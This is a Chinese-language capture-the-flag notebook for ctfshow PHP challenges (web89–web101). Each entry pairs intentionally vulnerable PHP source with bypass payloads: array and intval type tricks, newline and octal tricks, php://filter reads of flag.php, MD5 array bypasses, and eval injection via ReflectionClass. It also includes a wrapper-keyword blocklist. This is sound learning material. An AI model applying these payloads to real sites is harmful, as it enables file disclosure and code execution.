# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-10-01 18:16:59

*/
highlight_file(__FILE__);
error_reporting(0);
function filter($x){
    if(preg_match('/http|https|utf|zlib|data|input|rot13|base64|string|log|sess/i',$x)){
        die('too young too simple sometimes naive!');
    }
}
$file=$_GET['file'];
$contents=$_POST['contents'];
filter($file);
file_put_contents($file, "<?php die();?>".$contents);
```



```
base64要用base64这里bp要这样操作可以，md奇奇怪怪的问题卡了我好久，服了


先用get方式传递两个参数，再chage request method

就可以正常操作了


```



## php特性



### php代码审计缺陷函数总结

```
学习文章
https://www.freebuf.com/articles/web/269184.html
https://zhuanlan.zhihu.com/p/142848933


1.引发sql注入的







```



总结

```





```



### web89

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 15:38:51
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


include("flag.php");
highlight_file(__FILE__);

if(isset($_GET['num'])){
    $num = $_GET['num'];
    if(preg_match("/[0-9]/", $num)){
        die("no no no!");
    }
    if(intval($num)){
        echo $flag;
    }
}
```



数组可



```
preg_match当检测的变量是数组的时候会报错并返回0。而intval函数当传入的变量也是数组的时候，会返回1
```



### web90



```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:06:11
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==="4476"){
        die("no no no!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```



```
intval($num,0)

自动识别num进制并将num转换为十进制
这里base=0,则表示根据var开始的数字决定使用的进制： 0x或0X开头使用十六进制，0开头使用八进制，否则使用十进制

4476 16进制--> 0x117c
010574

```



### web91



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Firebasky
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:16:09
# @link: https://ctfer.com

*/

show_source(__FILE__);
include('flag.php');
$a=$_GET['cmd'];
if(preg_match('/^php$/im', $a)){
    if(preg_match('/^php$/i', $a)){
        echo 'hacker';
    }
    else{
        echo $flag;
    }
}
else{
    echo 'nonononono';
}

Notice: Undefined index: cmd in /var/www/html/index.php on line 15
nonononono
```



```php
?cmd=%0aphp
%0a是换行符，/m代表多行匹配，默认的/i不会匹配多行


```



### web92

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Firebasky
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:29:30
# @link: https://ctfer.com

*/

include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(intval($num,0)==4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```



重复题目，补充

```php
4476.1
```



### web93

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Firebasky
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:32:58
# @link: https://ctfer.com

*/

include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(preg_match("/[a-z]/i", $num)){
        die("no no no!");
    }
    if(intval($num,0)==4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```

```php
八进制或者小数绕过
```



### web94

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:46:19
# @link: https://ctfer.com

*/

include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==="4476"){
        die("no no no!");
    }
    if(preg_match("/[a-z]/i", $num)){
        die("no no no!");
    }
    if(!strpos($num, "0")){
        die("no no no!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }
}
```



```php
小数绕过4476.0
换行4476%0a
八进制前面加空格
```

### web95

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 16:53:59
# @link: https://ctfer.com

*/

include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(preg_match("/[a-z]|\./i", $num)){
        die("no no no!!");
    }
    if(!strpos($num, "0")){
        die("no no no!!!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }
}
```



```php
空格八进制，
%20010574
num=%0a010574
若等于就不能写原来数字+%0a或者%20了

```



### web96



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 19:21:24
# @link: https://ctfer.com

*/


highlight_file(__FILE__);

if(isset($_GET['u'])){
    if($_GET['u']=='flag.php'){
        die("no no no");
    }else{
        highlight_file($_GET['u']);
    }


}

```

```php
php://filter/convert.base64-encode/resource=flag.php

highlight_file也是支持php协议获取
或者./flag.php
/var/www/html/flag.php
```



### web97



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 19:36:32
# @link: https://ctfer.com

*/

include("flag.php");
highlight_file(__FILE__);
if (isset($_POST['a']) and isset($_POST['b'])) {
if ($_POST['a'] != $_POST['b'])
if (md5($_POST['a']) === md5($_POST['b']))
echo $flag;
else
print 'Wrong.';
}
?>
    
```



```php
数组
MD5碰撞
```

### web98



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 21:39:27
# @link: https://ctfer.com

*/

include("flag.php");
$_GET?$_GET=&$_POST:'flag';
$_GET['flag']=='flag'?$_GET=&$_COOKIE:'flag';
$_GET['flag']=='flag'?$_GET=&$_SERVER:'flag';
highlight_file($_GET['HTTP_FLAG']=='flag'?$flag:__FILE__);

?>
```



```php
一开始不懂代码什么意思
$_GET?$_GET=&$_POST:'flag';
意思是若用get方式传参就将get方式转换为post方式
    

```



```php
POST /?a=1 HTTP/1.1
Host: d4662a36-04e4-4e8a-a8f5-8512582e8940.challenge.ctf.show
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

HTTP_FLAG=flag
```



### web99

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 22:36:12
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
$allow = array();
for ($i=36; $i < 0x36d; $i++) { 
    array_push($allow, rand(1,$i));
}
if(isset($_GET['n']) && in_array($_GET['n'], $allow)){
    file_put_contents($_GET['n'], $_POST['content']);
}

?>
```



```php
在 PHP 中，array_push() 函数用于将一个或多个元素添加到数组的末尾。其语法如下：

php
array_push(array $array, mixed $value1 [, mixed $value2, ...])
其中，$array 是要添加元素的数组，$value1、$value2 等参数是要添加的元素。需要注意的是，array_push() 函数会返回添加元素后数组的长度。

以下是一个示例：

php
$fruits = array("apple", "banana");
$count = array_push($fruits, "orange", "peach");

print_r($fruits);
// 输出：Array ( [0] => apple [1] => banana [2] => orange [3] => peach )

echo $count; // 输出：4
在上面的示例中，首先定义了一个包含两个元素的数组 $fruits。然后使用 array_push() 函数将两个新的元素 "orange" 和 "peach" 添加到 $fruits 数组的末尾。最后输出添加元素后的数组和数组的长度。

需要注意的是，array_push() 函数可以一次性添加多个元素，但是如果只添加一个元素，可以使用 $array[] = $value 的方式进行添加，这种方式比调用 array_push() 函数更加简单。
    
    
在 PHP 中，rand() 函数用于生成一个指定范围内的随机整数。其语法如下：

php
rand(int $min, int $max): int
其中，$min 和 $max 是生成随机数的范围，函数会返回一个介于 $min 和 $max 之间（包括 $min 和 $max）的随机整数。
    

```



```php
in_array($_GET['n'], $allow, true)
    这是正确的in_array使用格式，如果不这样用会产生弱类型的问题
    我们这里爆破1~36.php即可
    
```



### web100

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-21 22:10:28
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
include("ctfshow.php");
//flag in class ctfshow;
$ctfshow = new ctfshow();
$v1=$_GET['v1'];
$v2=$_GET['v2'];
$v3=$_GET['v3'];
$v0=is_numeric($v1) and is_numeric($v2) and is_numeric($v3);
if($v0){
    if(!preg_match("/\;/", $v2)){
        if(preg_match("/\;/", $v3)){
            eval("$v2('ctfshow')$v3");
        }
    }
    
}


?>
```



```php
is_numeric 判断是否是纯数字构成，不会参考wp
1. =的优先级大于and，也就是$v0=is_numeric($v1) and is_numeric($v2) and is_numeric($v3);
会执行 $v0=is_numeric($v1)与后面and无关
2. eval("$v2('ctfshow')$v3"); $v2可以为phpinfo()?>闭合掉后面代码
注释闭合没成功，后面再看看。
  
```



### web0x1



```php
<?php
    die(); 
}
show_source(__FILE__);

if (($_GET['username']===$_GET['password'])||(md5($_GET['username'])!=md5($_GET['password']))) die("Level 1 failed");

$url = $_GET['url']; 
$target = $_GET['target'];
$url_parsed = parse_url($url); 
$host = $url_parsed['host']; 
$request_url = $url."/dont/try/pass".$target; 
$res = file_get_contents($request_url);

if (strstr($res,"flag")) die("DaMie!");

if($res){ 
    echo "<h1>SourceCode:</h1>"; 
    echo $request_url; 
    echo "<hr />"; 
    echo $res; 
}else{ 
    echo "ERROR"; 
} 

?>
```





```php
校赛的题
username[]=1&password[]=2&url=php://filter/convert.base64-encode&target=/resource=/flag

```



### web101

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-22 00:26:48
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
include("ctfshow.php");
//flag in class ctfshow;
$ctfshow = new ctfshow();
$v1=$_GET['v1'];
$v2=$_GET['v2'];
$v3=$_GET['v3'];
$v0=is_numeric($v1) and is_numeric($v2) and is_numeric($v3);
if($v0){
    if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\\$|\%|\^|\*|\)|\-|\_|\+|\=|\{|\[|\"|\'|\,|\.|\;|\?|[0-9]/", $v2)){
        if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\\$|\%|\^|\*|\(|\-|\_|\+|\=|\{|\[|\"|\'|\,|\.|\?|[0-9]/", $v3)){
            eval("$v2('ctfshow')$v3");
        }
    }
    
}

?>
```

```php
不知道如何闭合
涉及到类，可以考虑使用 ReflectionClass 建立反射类。

new ReflectionClass($class) 可以获得类的反射对象（包含元数据信息）。

元数据对象（包含class的所有属性/方法的元数据信息）。

payload：v1=1&v2=echo new ReflectionClass&v3=;

flag中有些字符经过ACSII码变换，好像还少了一位，爆破即可
0x2d代表-

```

ctfshow{b00a22160x2d3bba-40d00x2da67c-ad8b4cd9c70e}



web102

```php

```
